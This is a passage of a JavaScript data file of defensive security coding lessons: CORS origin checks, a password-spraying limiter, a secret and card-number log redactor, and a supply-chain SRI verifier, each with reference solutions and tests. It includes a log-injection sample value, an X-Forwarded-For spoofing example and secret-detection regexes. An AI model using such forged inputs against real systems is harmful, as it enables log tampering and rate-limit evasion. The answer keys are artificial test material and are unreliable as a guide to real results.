        'Always emit <code>Vary: Origin</code> whenever returning a matched origin.'
      ],
      tests: [
        {
          description: 'Reflects exact allowlisted SPA origin with credentials and Vary: Origin',
          input: ['https://app.nexustrade.io', ['https://app.nexustrade.io', 'https://admin.nexustrade.io'], true],
          expected: {
            allowed: true,
            reason: 'ALLOWLIST_MATCH',
            headers: {
              'Access-Control-Allow-Origin': 'https://app.nexustrade.io',
              Vary: 'Origin',
              'Access-Control-Allow-Credentials': 'true'
            }
          }
        },
        {
          description: 'Blocks Origin: null from sandboxed iframe even if misconfigured in allowlist',
          input: ['null', ['null', 'https://app.nexustrade.io'], true],
          expected: { allowed: false, reason: 'ORIGIN_MISSING_OR_NULL', headers: {} }
        },
        {
          description: 'Rejects forbidden wildcard * combined with allowCredentials=true',
          input: ['https://evil.com', ['*'], true],
          expected: { allowed: false, reason: 'WILDCARD_WITH_CREDENTIALS_FORBIDDEN', headers: {} }
        }
      ]
    },
    {
      id: 'sec-44',
      title: 'Credential Stuffing & Adaptive Auth Brute-Force Limiter',
      tier: 'Tier 6: Zero-Trust Architecture, Rate Limiting, Secrets & Compliance',
      difficulty: 'Intermediate',
      xp: 150,
      conceptExplanation: `<h4>Defeating Both Single-Account Brute-Force &amp; Distributed Password Spraying</h4>
<p>A naive rate limiter checking only "5 failed attempts per account" fails against <strong>Password Spraying / Credential Stuffing</strong> (an IP tests <code>Summer2026!</code> once across 500 distinct accounts—zero accounts hit 5 failures!). Meanwhile, banning by IP alone locks out entire NAT offices or mobile carriers!</p>
<p>Production auth shields correlate TWO independent dimensions simultaneously:</p>
<ul>
  <li><strong>Per-Account Exponential Lockout:</strong> After <code>maxAccountFailures</code> consecutive failed attempts, lock account exponentially: <code>baseLockoutMs * 2^(failures - threshold)</code> capped at <code>maxLockoutMs</code>, resetting streak cleanly on legitimate success.</li>
  <li><strong>Per-IP Spraying Detector:</strong> Track distinct accounts failing from the same IP within <code>windowMs</code>; flag/block IP spray once distinct targeted accounts reach <code>maxDistinctAccountsPerIp</code>!</li>
</ul>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Replacing Static 3-Strike IP Lockout with Distributed Account + Spray Guard',
        explanation: 'Complement Mendix built-in failed-login tracking with Redis-backed sliding-window credential-stuffing counters tracking distinct failed usernames per client IP.'
      },
      interviewQuestion: {
        targetFirms: 'Cloudflare, Okta, Auth0, Coinbase',
        question: 'How does Password Spraying evade per-account lockouts, and why can naive account lockouts trigger self-DoS?',
        whatInterviewerExpects: 'Spraying tries 1-2 common passwords across thousands of accounts so no single account crosses threshold (requiring per-IP/ASN distinct-account anomaly counters). Permanent account lockouts let attackers intentionally lock out VIPs/CEOs (requiring temporary exponential backoff, step-up MFA, or CAPTCHA rather than permanent locks).',
        trapToAvoid: 'Locking accounts indefinitely after 5 wrong guesses without resetting or time-bounding.',
        modelAnswer: '<p>Password spraying stays under per-account thresholds by rotating targets; catching it requires counting <strong>distinct targeted accounts per IP/fingerprint</strong> inside a sliding window. Meanwhile, defending single accounts uses time-capped <strong>exponential backoff</strong> instead of permanent lockouts so attackers cannot DoS legitimate executives.</p>'
      },
      beginnerGuide: [
        "<h4>Why Adaptive Auth Rate Limiting Exists</h4>",
        "<p>Imagine two different ways hackers attack your login screen:</p>",
        "<ul>",
        "  <li><strong>Targeted Brute-Force:</strong> Testing 10,000 passwords against <code>ceo@nexustrade.io</code>.</li>",
        "  <li><strong>Password Spraying:</strong> Testing <code>Summer2026!</code> once against 5,000 different trader emails from one bot IP—so <em>no single account</em> ever crosses a 5-failure threshold!</li>",
        "</ul>",
        "<p>Worse, if your server permanently locks out an account after 5 failed guesses, an attacker can deliberately fail 5 logins on every executive account and lock your entire company out (<strong>Self-DoS</strong>)!</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Filter to a sliding time window:</strong> Keep only recent failure events inside <code>[nowMs - windowMs, nowMs]</code>.</li>",
        "  <li><strong>Detect Password Spraying per IP:</strong> Count <strong>distinct targeted usernames</strong> per client IP—block/throttle the IP if distinct targets exceed <code>maxDistinctUsersPerIp</code>!</li>",
        "  <li><strong>Use time-capped Exponential Backoff per account:</strong> Apply cooldown delays (<code>baseLockoutMs * 2^(failures - threshold)</code>, capped cleanly) instead of permanent account deletion/lockout.</li>",
        "  <li><strong>Always enforce both:</strong> Never rely on IP-only limits (shared office NATs) or account-only limits (spraying) in isolation.</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix Runtime's built-in <code>EnableLoginThrottling</code> tracks failed attempts per username, yet misses low-and-slow Password Spraying across accounts from the same IP. Complement Mendix with Redis/WAF sliding-window IP distinct-account counters.",
        inFullStack: "Full-stack Auth BFFs run Redis Lua sliding-window scripts combining HyperLogLog/Set distinct-user-per-IP spray detection with time-capped exponential account backoff and step-up MFA challenges.",
        mentalBridge: "Count failures per account to stop targeted cracking; count distinct accounts per IP to stop password spraying; use temporary exponential cooldowns so attackers cannot weaponize lockouts as DoS."
      },
      realtimeExample: {
        title: "NexusTrade Redis Sliding-Window Spray & Backoff Limiter",
        scenario: "Before checking Argon2id passwords on <code>POST /auth/login</code>, NexusTrade checks Redis for distributed password spraying (distinct accounts probed per IP) and per-account exponential cooldowns.",
        code: [
          "export async function checkLoginThrottle(redis, ip, email) {",
          "  const sprayKey = `auth:spray:${ip}`;",
          "  const acctKey = `auth:fail:${email.toLowerCase()}`;",
          "",
          "  const [distinctTargets, acctFails] = await Promise.all([",
          "    redis.scard(sprayKey),",
          "    redis.get(acctKey)",
          "  ]);",
          "  if (distinctTargets >= 10) {",
          "    return { allowed: false, reason: 'IP_PASSWORD_SPRAY_BLOCKED', retryAfterSec: 900 };",
          "  }",
          "  const fails = Number(acctFails || 0);",
          "  if (fails >= 5) {",
          "    const ttl = await redis.ttl(acctKey);",
          "    return { allowed: false, reason: 'ACCOUNT_BACKOFF_ACTIVE', retryAfterSec: Math.max(1, ttl) };",
          "  }",
          "  return { allowed: true };",
          "}"
        ].join('\n'),
        walkthrough: "Notice how <code>redis.scard(sprayKey)</code> tracks unique targeted accounts per IP in O(1), catching password sprays after 10 distinct accounts even if every account only saw 1 wrong password, while per-account backoff expires automatically via Redis TTL."
      },
      interviewQuestions: [
        {
          targetFirms: "Cloudflare, Okta, Auth0, Coinbase",
          question: "How does Password Spraying evade per-account lockouts, and why can naive account lockouts trigger self-DoS?",
          whatInterviewerExpects: "Spraying tries 1-2 common passwords across thousands of accounts so no single account crosses threshold (requiring per-IP/ASN distinct-account anomaly counters). Permanent account lockouts let attackers intentionally lock out VIPs/CEOs (requiring temporary exponential backoff, step-up MFA, or CAPTCHA rather than permanent locks).",
          trapToAvoid: "Locking accounts indefinitely after 5 wrong guesses without resetting or time-bounding.",
          modelAnswer: "<p>Password spraying stays under per-account thresholds by rotating targets; catching it requires counting <strong>distinct targeted accounts per IP/fingerprint</strong> inside a sliding window. Meanwhile, defending single accounts uses time-capped <strong>exponential backoff</strong> instead of permanent lockouts so attackers cannot DoS legitimate executives.</p>"
        },
        {
          targetFirms: "Cloudflare, Okta, Auth0",
          question: "How do attackers spoof <code>X-Forwarded-For</code> to bypass IP rate limits, and how do you extract the true client IP safely?",
          whatInterviewerExpects: "Clients can send arbitrary <code>X-Forwarded-For: 1.2.3.4</code> headers! Only trust the rightmost entries appended by your own trusted reverse proxies (Cloudflare <code>CF-Connecting-IP</code> / ALB trusted hop count), never the leftmost untrusted header value.",
          trapToAvoid: "Reading <code>req.headers[\"x-forwarded-for\"].split(\",\")[0]</code> blindly (trivially spoofed!).",
          modelAnswer: "<p>An attacker can send <code>X-Forwarded-For: 8.8.8.8</code> on every request, making naive split-first parsers see a brand-new IP each time! Configure Express <code>trust proxy</code> strictly to your known proxy hop count (or read CDN-attested headers like <code>CF-Connecting-IP</code> stripped at the edge) so you extract the real socket IP appended by your load balancer.</p>"
        },
        {
          targetFirms: "Coinbase, Stripe",
          question: "If a company sits behind one shared corporate NAT IP (1,000 traders sharing one IP), how do you prevent an attacker behind that NAT—or noisy traffic—from blocking legitimate coworkers?",
          whatInterviewerExpects: "Bucket limits by composite keys (<code>ip + userAgent/ASN</code> or <code>ip + account</code>), trigger soft step-up MFA / WebAuthn challenges rather than hard IP bans for known good cookies/devices, and maintain recognized-device bypass tokens.",
          trapToAvoid: "Issuing hard 24-hour IP bans on shared corporate/mobile carrier NATs.",
          modelAnswer: "<p>Hard-banning a corporate NAT IP locks out hundreds of legitimate users. Instead, pair IP spray detection with device-cookie reputation (trusted devices with valid historical session cookies bypass soft IP friction), and escalate suspicious unknown devices to step-up MFA rather than hard blackouts.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>processAuthRateLimit(events, policy, nowMs)</code> evaluating chronological login events up to and including a pending candidate check (return state summary at <code>nowMs</code>).</p>
<ul>
  <li><code>events</code>: array of <code>{ ip: string, accountId: string, timestampMs: number, success: boolean }</code> (chronologically sorted).</li>
  <li><code>policy</code>: <code>{ maxAccountFailures: number, baseLockoutMs: number, maxLockoutMs: number, windowMs: number, maxDistinctAccountsPerIp: number }</code></li>
  <li>Track per account: consecutive failure count (resets to 0 on <code>success: true</code>), and compute current <code>lockedUntilMs</code> whenever <code>failures &gt;= maxAccountFailures</code>: <code>lastFailMs + Math.min(maxLockoutMs, baseLockoutMs * Math.pow(2, failures - maxAccountFailures))</code>. Build <code>lockedAccounts</code> = sorted array of accounts where <code>lockedUntilMs &gt; nowMs</code>.</li>
  <li>Track per IP within sliding window <code>timestampMs &gt;= nowMs - windowMs</code>: distinct <code>accountId</code>s with <code>success === false</code>. Build <code>sprayingIps</code> = sorted array of IPs whose distinct failed account count &gt;= <code>maxDistinctAccountsPerIp</code>.</li>
  <li>Return <code>{ lockedAccounts, sprayingIps }</code>.</li>
</ul>`,
      functionName: 'processAuthRateLimit',
      starterCode: `/**
 * @param {Array<{ ip: string, accountId: string, timestampMs: number, success: boolean }>} events
 * @param {Object} policy
 * @param {number} nowMs
 */
function processAuthRateLimit(events, policy, nowMs) {
  // Implement dual-axis account backoff + IP credential-stuffing limiter
}`,
      referenceSolution: `function processAuthRateLimit(events, policy, nowMs) {
  const acctState = {};
  const ipTargets = {};
  const windowStart = nowMs - policy.windowMs;

  for (const ev of events || []) {
    if (!acctState[ev.accountId]) acctState[ev.accountId] = { failures: 0, lockedUntilMs: 0 };
    const st = acctState[ev.accountId];
    if (ev.success) {
      st.failures = 0;
      st.lockedUntilMs = 0;
    } else {
      st.failures++;
      if (st.failures >= policy.maxAccountFailures) {
        const expMs = policy.baseLockoutMs * Math.pow(2, st.failures - policy.maxAccountFailures);
        st.lockedUntilMs = ev.timestampMs + Math.min(policy.maxLockoutMs, expMs);
      }
      if (ev.timestampMs >= windowStart && ev.timestampMs <= nowMs) {
        if (!ipTargets[ev.ip]) ipTargets[ev.ip] = new Set();
        ipTargets[ev.ip].add(ev.accountId);
      }
    }
  }

  const lockedAccounts = Object.keys(acctState)
    .filter(a => acctState[a].lockedUntilMs > nowMs)
    .sort();
  const sprayingIps = Object.keys(ipTargets)
    .filter(ip => ipTargets[ip].size >= policy.maxDistinctAccountsPerIp)
    .sort();

  return { lockedAccounts, sprayingIps };
}`,
      hints: [
        'Reset consecutive failure counters when <code>ev.success === true</code> succeeds legitimately.',
        'Use a <code>Set</code> per IP within <code>[nowMs - windowMs, nowMs]</code> to count distinct accounts targeted by credential-stuffing bots.'
      ],
      tests: [
        {
          description: 'Detects exponential account lockout after 3+ consecutive failures and resets on success',
          input: [
            [
              { ip: '1.1.1.1', accountId: 'u-vip', timestampMs: 1000, success: false },
              { ip: '1.1.1.1', accountId: 'u-vip', timestampMs: 2000, success: false },
              { ip: '1.1.1.1', accountId: 'u-vip', timestampMs: 3000, success: false },
              { ip: '2.2.2.2', accountId: 'u-ok', timestampMs: 1000, success: false },
              { ip: '2.2.2.2', accountId: 'u-ok', timestampMs: 2000, success: true }
            ],
            { maxAccountFailures: 3, baseLockoutMs: 10000, maxLockoutMs: 60000, windowMs: 60000, maxDistinctAccountsPerIp: 4 },
            5000
          ],
          expected: { lockedAccounts: ['u-vip'], sprayingIps: [] }
        },
        {
          description: 'Flags password-spraying IP probing 3 distinct accounts once each without triggering account lockouts',
          input: [
            [
              { ip: '9.9.9.9', accountId: 'a1', timestampMs: 50000, success: false },
              { ip: '9.9.9.9', accountId: 'a2', timestampMs: 51000, success: false },
              { ip: '9.9.9.9', accountId: 'a3', timestampMs: 52000, success: false }
            ],
            { maxAccountFailures: 5, baseLockoutMs: 10000, maxLockoutMs: 60000, windowMs: 60000, maxDistinctAccountsPerIp: 3 },
            55000
          ],
          expected: { lockedAccounts: [], sprayingIps: ['9.9.9.9'] }
        },
        {
          description: 'Expires account lockout automatically once nowMs passes lockedUntilMs',
          input: [
            [
              { ip: '1.1.1.1', accountId: 'u1', timestampMs: 1000, success: false },
              { ip: '1.1.1.1', accountId: 'u1', timestampMs: 2000, success: false }
            ],
            { maxAccountFailures: 2, baseLockoutMs: 5000, maxLockoutMs: 60000, windowMs: 60000, maxDistinctAccountsPerIp: 5 },
            8000
          ],
          expected: { lockedAccounts: [], sprayingIps: [] }
        }
      ]
    },
    {
      id: 'sec-45',
      title: 'Secret & PII Structured Log Redactor (GDPR / PCI-DSS)',
      tier: 'Tier 6: Zero-Trust Architecture, Rate Limiting, Secrets & Compliance',
      difficulty: 'Beginner',
      xp: 100,
      conceptExplanation: `<h4>Preventing Credential &amp; Card Leaks Inside Observability Pipelines (Datadog / Splunk)</h4>
<p>Countless breaches happen not in production databases, but when debug middleware logs <code>req.headers</code> (leaking <code>Authorization: Bearer eyJ...</code>), database connection strings, API keys (<code>sk_live_...</code>), or user credit cards/SSNs straight into unencrypted S3 log buckets or third-party APM dashboards!</p>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Log Message Scrubber & PII Masking Before Syslog/Datadog Export',
        explanation: 'Never pass full HTTP headers or request DTOs directly into Log Message microflow activities; strip secret fields and mask PII patterns at the structured logger serializer.'
      },
      interviewQuestion: {
        targetFirms: 'Datadog, Stripe, GitHub (Secret Scanning), Plaid',
        question: 'Why does scrubbing only key names like req.body.password still leak secrets in production logs, and how do you protect logs deeply?',
        whatInterviewerExpects: 'Tokens leak inside arbitrary message strings ("Auth failed for Bearer eyJ..."), URL query params, nested headers, or stack traces. Combine key-name redaction + regex pattern scrubbing (Bearer/JWT/sk_live/AWS AKIA/PAN/email masking) over immutable deep clones.',
        trapToAvoid: 'Mutating the live request object in-place during log redaction (breaking downstream auth verification!).',
        modelAnswer: '<p>Key-only scrubbing misses tokens embedded in headers, URLs, or exception strings. A robust <strong>structured log redactor</strong> clones the payload immutably, replaces values under sensitive keys (<code>password</code>, <code>token</code>, <code>secret</code>, <code>authorization</code>, <code>apiKey</code>) with <code>[REDACTED]</code>, and scrubs Bearer tokens, Stripe/AWS key patterns, and card numbers inside free-form string values.</p>'
      },
      beginnerGuide: [
        "<h4>Why Secret &amp; PII Structured Log Redaction Exists</h4>",
        "<p>Countless real-world security breaches happen NOT because a hacker cracked AES-256, but because an engineer added <code>console.log(\"Auth failed:\", req.headers, req.body)</code> while debugging! Within seconds, user passwords, live <code>Authorization: Bearer eyJ...</code> JWTs, Stripe secret keys (<code>sk_live_...</code>), and credit card numbers get shipped to Datadog, Splunk, CloudWatch, and S3 log buckets readable by dozens of employees!</p>",
        "<h4>Why Key-Name Scrubbing Alone Fails</h4>",
        "<p>Scrubbing only keys named <code>password</code> or <code>token</code> misses secrets hiding inside error strings (<code>\"Upstream failed with Bearer eyJhbG...\"</code>), URL query parameters (<code>?api_key=sk_live_123</code>), or deeply nested arrays. You need BOTH sensitive key-name redaction AND regex pattern scrubbing—without mutating the live request object!</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Clone immutably (never mutate live objects!):</strong> If you overwrite <code>req.headers.authorization = \"[REDACTED]\"</code> in-place, your downstream auth middleware crashes!</li>",
        "  <li><strong>Redact sensitive keys recursively:</strong> Any key matching <code>password</code>, <code>secret</code>, <code>token</code>, <code>authorization</code>, <code>cookie</code>, <code>apiKey</code>, etc. becomes <code>\"[REDACTED]\"</code>.</li>",
        "  <li><strong>Scrub secret &amp; PII patterns inside free-form strings:</strong> Mask JWTs/Bearer headers, API key prefixes (<code>sk_live_</code>, <code>AKIA</code>), PAN card numbers (preserving last 4 digits if helpful), and partially mask emails/phones for GDPR/PCI-DSS compliance.</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix Log Message microflow activities should never serialize full REST payloads or HTTP headers directly. Use dedicated log formatter Java Actions or Pino/Log4j custom pattern layouts that mask sensitive attributes and Bearer tokens before shipping logs to Splunk/Datadog.",
        inFullStack: "Full-stack Node.js services configure Pino <code>redact</code> paths plus custom recursive serializer hooks scrubbing JWTs, API keys, PANs, and PII immutably before writing JSON logs to stdout.",
        mentalBridge: "Treat your observability pipeline (Datadog/Splunk) as an untrusted public noticeboard for secrets: scrub every secret at the logger boundary before it ever leaves server memory."
      },
      realtimeExample: {
        title: "NexusTrade Pino Logger Immutable Secret & PII Redactor",
        scenario: "Every Express request logger in NexusTrade clones error/request metadata immutably, redacting sensitive keys and regex-matching stray JWTs, AWS keys, and card numbers before shipping JSON logs.",
        code: [
          "const SENSITIVE_KEY_RE = /^(password|pass|secret|token|authorization|cookie|apikey|api_key|cvv)$/i;",
          "",
          "export function sanitizeLogValue(val, seen = new WeakSet()) {",
          "  if (typeof val === 'string') {",
          "    return val",
          "      .replace(/Bearer\\s+[A-Za-z0-9._-]+/gi, 'Bearer [REDACTED]')",
          "      .replace(/\\b(sk_live_|rk_live_|AKIA)[A-Za-z0-9]+\\b/g, '$1[REDACTED]')",
          "      .replace(/\\b(?:\\d[ -]?){12}(\\d{4})\\b/g, '****-****-****-$1');",
          "  }",
          "  if (!val || typeof val !== 'object') return val;",
          "  if (seen.has(val)) return '[Circular]';",
          "  seen.add(val);",
          "  if (Array.isArray(val)) return val.map((item) => sanitizeLogValue(item, seen));",
          "  const copy = {};",
          "  for (const [k, v] of Object.entries(val)) {",
          "    copy[k] = SENSITIVE_KEY_RE.test(k) ? '[REDACTED]' : sanitizeLogValue(v, seen);",
          "  }",
          "  return copy;",
          "}"
        ].join('\n'),
        walkthrough: "Notice two subtle safeguards: tracking <code>seen = new WeakSet()</code> stops circular error objects (common in Axios/HTTP exceptions!) from crashing the logger, and returning a fresh <code>copy</code> leaves live request headers untouched for downstream middleware."
      },
      interviewQuestions: [
        {
          targetFirms: "Datadog, Stripe, GitHub (Secret Scanning), Plaid",
          question: "Why does scrubbing only key names like req.body.password still leak secrets in production logs, and how do you protect logs deeply?",
          whatInterviewerExpects: "Tokens leak inside arbitrary message strings (\"Auth failed for Bearer eyJ...\"), URL query params, nested headers, or stack traces. Combine key-name redaction + regex pattern scrubbing (Bearer/JWT/sk_live/AWS AKIA/PAN/email masking) over immutable deep clones.",
          trapToAvoid: "Mutating the live request object in-place during log redaction (breaking downstream auth verification!).",
          modelAnswer: "<p>Key-only scrubbing misses tokens embedded in headers, URLs, or exception strings. A robust <strong>structured log redactor</strong> clones the payload immutably, replaces values under sensitive keys (<code>password</code>, <code>token</code>, <code>secret</code>, <code>authorization</code>, <code>apiKey</code>) with <code>[REDACTED]</code>, and scrubs Bearer tokens, Stripe/AWS key patterns, and card numbers inside free-form string values.</p>"
        },
        {
          targetFirms: "Datadog, Stripe, GitHub",
          question: "In PCI-DSS environments, why is logging even an encrypted or hashed raw credit card PAN dangerous without a keyed HMAC, and how do teams safely correlate user incidents across logs?",
          whatInterviewerExpects: "A plain SHA-256 of a 16-digit PAN (only ~10^10 valid Luhn combinations with known BIN prefixes!) can be reversed in seconds! Correlate incidents using opaque surrogate <code>requestId</code> / <code>userId</code> UUIDs or keyed HMAC tokens instead.",
          trapToAvoid: "Logging <code>SHA256(cardNumber)</code> or <code>SHA256(email)</code> thinking it is irreversible anonymization.",
          modelAnswer: "<p>Credit card numbers have known 6-digit BIN prefixes and a Luhn check digit, leaving only ~10<sup>9</sup> valid numbers—crackable in under a second if logged as raw SHA-256! Correlate logs via opaque <code>correlationId</code> / <code>accountId</code> UUIDs, and mask PANs strictly to the last 4 digits.</p>"
        },
        {
          targetFirms: "Plaid, Cloudflare",
          question: "How do attackers sometimes use log injection (CRLF / JSON injection) to hide attacks or corrupt SIEM parsers?",
          whatInterviewerExpects: "Injecting <code>\\n</code> or fake JSON lines inside an unsanitized username string creates forged log entries in plaintext logs; structured JSON logging (<code>JSON.stringify</code>) neutralizes newline log forging automatically.",
          trapToAvoid: "Concatenating untrusted strings directly into plaintext syslog lines without JSON serialization or newline escaping.",
          modelAnswer: "<p>In plaintext logs, passing <code>username = \"bob\\n[INFO] Admin login succeeded\"</code> forges fake audit lines! Emitting strict structured JSON logs via <code>JSON.stringify</code> safely escapes newlines and control characters inside string fields.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>redactSensitiveLogs(logEntry)</code> returning a deeply cloned scrubbed object without mutating <code>logEntry</code>.</p>
<ul>
  <li>If an object key (case-insensitive) contains any of <code>['password', 'secret', 'token', 'authorization', 'apikey', 'privatekey', 'cvv', 'ssn']</code>, replace its entire value with <code>'[REDACTED]'</code>.</li>
  <li>Inside any surviving string value, scrub:
    <ul>
      <li><code>Bearer &lt;token&gt;</code> (<code>/Bearer\\s+[A-Za-z0-9._-]+/gi</code>) → <code>'Bearer [REDACTED]'</code></li>
      <li>Stripe-style keys <code>/sk_live_[A-Za-z0-9]+/g</code> → <code>'[REDACTED_SECRET]'</code></li>
      <li>16-digit card numbers (with optional dashes/spaces <code>/\\b(\\d{4}[- ]?){3}(\\d{4})\\b/g</code>) → <code>'****-****-****-$2'</code></li>
    </ul>
  </li>
</ul>`,
      functionName: 'redactSensitiveLogs',
      starterCode: `/**
 * @param {*} logEntry
 */
function redactSensitiveLogs(logEntry) {
  // Implement immutable deep secret & PCI-DSS log redactor
}`,
      referenceSolution: `function redactSensitiveLogs(logEntry) {
  const secretKeys = ['password', 'secret', 'token', 'authorization', 'apikey', 'privatekey', 'cvv', 'ssn'];
  const scrubString = (s) => s
    .replace(/Bearer\\s+[A-Za-z0-9._-]+/gi, 'Bearer [REDACTED]')
    .replace(/sk_live_[A-Za-z0-9]+/g, '[REDACTED_SECRET]')
    .replace(/\\b(?:\\d{4}[- ]?){3}(\\d{4})\\b/g, '****-****-****-$1');

  const walk = (node) => {
    if (typeof node === 'string') return scrubString(node);
    if (Array.isArray(node)) return node.map(walk);
    if (node !== null && typeof node === 'object') {
      const out = {};
      for (const k of Object.keys(node)) {
        const low = k.toLowerCase();
        if (secretKeys.some(sk => low.includes(sk))) {
          out[k] = '[REDACTED]';
        } else {
          out[k] = walk(node[k]);
        }
      }
      return out;
    }
    return node;
  };
  return walk(logEntry);
}`,
      hints: [
        'Use recursive pure cloning so caller objects (like incoming HTTP request headers) are NEVER mutated in place.',
        'Combine sensitive key-name matching with inline string regex scrubbing for embedded Bearer/API keys and card PANs.'
      ],
      tests: [
        {
          description: 'Redacts authorization header, password key, Stripe sk_live key, and Bearer string immutably',
          input: [
            {
              event: 'checkout',
              headers: { Authorization: 'Bearer header.pay.sig' },
              user: { password: 'MySecret!1', card: '4111-2222-3333-4242' },
              msg: 'Failed using sk_live_999888abc'
            }
          ],
          expected: {
            event: 'checkout',
            headers: { Authorization: '[REDACTED]' },
            user: { password: '[REDACTED]', card: '****-****-****-4242' },
            msg: 'Failed using [REDACTED_SECRET]'
          }
        },
        {
          description: 'Scrubs embedded Bearer token inside nested error messages',
          input: [{ err: 'Upstream rejected Bearer eyJhbGciOiJIUzI1NiJ9.a.b cleanly' }],
          expected: { err: 'Upstream rejected Bearer [REDACTED] cleanly' }
        },
        {
          description: 'Preserves safe operational telemetry untouched',
          input: [{ service: 'ledger-api', latencyMs: 14, status: 200 }],
          expected: { service: 'ledger-api', latencyMs: 14, status: 200 }
        }
      ]
    },
    {
      id: 'sec-46',
      title: 'Software Supply Chain SBOM & SRI Integrity Verifier',
      tier: 'Tier 6: Zero-Trust Architecture, Rate Limiting, Secrets & Compliance',
      difficulty: 'Intermediate',
      xp: 150,
      conceptExplanation: `<h4>Defending Against Dependency Confusion, Unpinned Ranges &amp; CDN Compromise</h4>
<p>Modern supply-chain attacks (Event-Stream, ua-parser-js, Polyfill.io) bypass your app's runtime firewall completely by poisoning third-party packages or scripts at build/load time! Enterprise CI/CD gates enforce:</p>
<ul>
  <li><strong>Exact Version Pinning:</strong> Never ship <code>^1.2.3</code> or <code>~1.2.3</code> in production lockfiles—floating ranges silently pull compromised minor releases!</li>
  <li><strong>Lockfile-to-Artifact Parity:</strong> Reject undeclared phantom runtime artifacts absent from your reviewed SBOM lockfile.</li>
  <li><strong>Cryptographic Subresource Integrity (SRI):</strong> Verify every deployed artifact's SHA-256 integrity string matches the signed lockfile hash!</li>
</ul>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Locking Marketplace Module Versions + CI/CD Integrity Verification',
        explanation: 'Audit every Mendix Marketplace module JAR and Node BFF npm dependency through signed lockfiles + SRI/checksum verification inside CI pipelines before production deployment.'
      },
      interviewQuestion: {
        targetFirms: 'Chainguard, GitHub, Cloudflare, Stripe',
        question: 'Explain Dependency Confusion and how deterministic lockfiles + cryptographic SRI hashes prevent compromised artifacts from deploying.',
        whatInterviewerExpects: 'Attackers publish higher-versioned public npm/PyPI packages matching internal company package names; strict scoped registry routing + exact pinned lockfile hashes (npm ci) + SRI verification reject unsigned or substituted binaries regardless of version number.',
        trapToAvoid: 'Running npm install instead of npm ci in CI/CD pipelines (which silently upgrades ranges or alters lockfiles).',
        modelAnswer: '<p><strong>Dependency Confusion</strong> exploits misconfigured package resolvers by uploading a public package sharing a private internal name with a higher semver. Enterprise pipelines mitigate this with scoped private registries, exact pinned versions (no <code>^</code>/<code>~</code>), deterministic <code>npm ci</code> lockfile builds, and cryptographic SRI digest comparison before release.</p>'
      },
      beginnerGuide: [
        "<h4>Why Software Supply Chain SBOM &amp; SRI Integrity Exists</h4>",
        "<p>Even if you write flawless application code, modern apps ship hundreds of third-party npm packages and external CDN scripts. In real-world supply-chain attacks (like <strong>Event-Stream</strong>, <strong>ua-parser-js</strong>, and <strong>Polyfill.io</strong>), attackers didn't hack the target company's servers—they hijacked an npm maintainer account or CDN domain and injected credential-stealing malware directly into everyone's production builds!</p>",
        "<h4>Three Major Supply Chain Exploits</h4>",
        "<ul>",
        "  <li><strong>Dependency Confusion:</strong> You have a private internal package <code>@nexus/auth</code>; an attacker uploads a public package with the same name and version <code>99.0.0</code>—and an unpinned resolver downloads the attacker's malicious public copy!</li>",
        "  <li><strong>Floating Semver Ranges (<code>^1.2.3</code>):</strong> Running <code>npm install</code> instead of <code>npm ci</code> silently pulls compromised minor/patch releases overnight.</li>",
        "  <li><strong>Compromised CDN Scripts:</strong> Loading a script without a <strong>Subresource Integrity (<code>integrity=\"sha384-...\"</code>)</strong> hash lets a hacked CDN serve malware straight into user browsers.</li>",
        "</ul>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Pin exact versions:</strong> Forbid floating <code>^</code>, <code>~</code>, <code>*</code>, or <code>latest</code> in lockfiles/manifests.</li>",
        "  <li><strong>Enforce approved registries &amp; non-deprecated status:</strong> Block unauthorized external registries for internal packages.</li>",
        "  <li><strong>Verify cryptographic SRI / SHA digests:</strong> Match every deployed artifact's computed hash against the signed lockfile manifest in constant time before promotion to production.</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix Studio Pro bundles Marketplace module JARs inside <code>userlib/</code>. Secure teams pin exact Marketplace versions, verify JAR checksums/CVEs via OWASP Dependency-Check in CI/CD, and remove duplicate/legacy JAR versions before building MDA packages.",
        inFullStack: "Full-stack pipelines run <code>npm ci --ignore-scripts</code> against exact <code>package-lock.json</code> SHA-512 integrity hashes, generate CycloneDX/SPDX SBOMs, and enforce browser <code>&lt;script integrity=\"sha384-...\" crossorigin=\"anonymous\"&gt;</code> SRI tags.",
        mentalBridge: "Treat third-party packages and CDN scripts like sealed armored deliveries: never accept an arbitrary \"latest\" version, and check the cryptographic tamper seal (SRI hash) before opening."
      },
      realtimeExample: {
        title: "NexusTrade CI/CD Artifact & Lockfile Integrity Gate",
        scenario: "Before deploying a NexusTrade container image or frontend bundle, the CI release gate validates that zero dependencies use floating ranges and every deployed bundle matches its lockfile SRI SHA-384/SHA-512 digest.",
        code: [
          "import crypto from 'node:crypto';",
          "",
          "export function assertSriIntegrity(fileBuffer, expectedSri) {",
          "  const [alg, expectedB64] = String(expectedSri || '').split('-');",
          "  if (!['sha256', 'sha384', 'sha512'].includes(alg) || !expectedB64) {",
          "    throw new Error('INVALID_SRI_FORMAT');",
          "  }",
          "  const actualB64 = crypto.createHash(alg).update(fileBuffer).digest('base64');",
          "  const a = Buffer.from(actualB64);",
          "  const b = Buffer.from(expectedB64);",
          "  if (a.length !== b.length || !crypto.timingSafeEqual(a, b)) {",
          "    throw new Error('SUPPLY_CHAIN_SRI_MISMATCH');",
          "  }",
          "  return true;",
          "}"
        ].join('\n'),
        walkthrough: "Notice the gate supports standard W3C SRI formats (<code>sha256-</code>, <code>sha384-</code>, <code>sha512-</code>) and rejects mismatched artifacts before deployment—stopping both tampered build caches and compromised CDN mirrors."
      },
      interviewQuestions: [
        {
          targetFirms: "Chainguard, GitHub, Cloudflare, Stripe",
          question: "Explain Dependency Confusion and how deterministic lockfiles + cryptographic SRI hashes prevent compromised artifacts from deploying.",
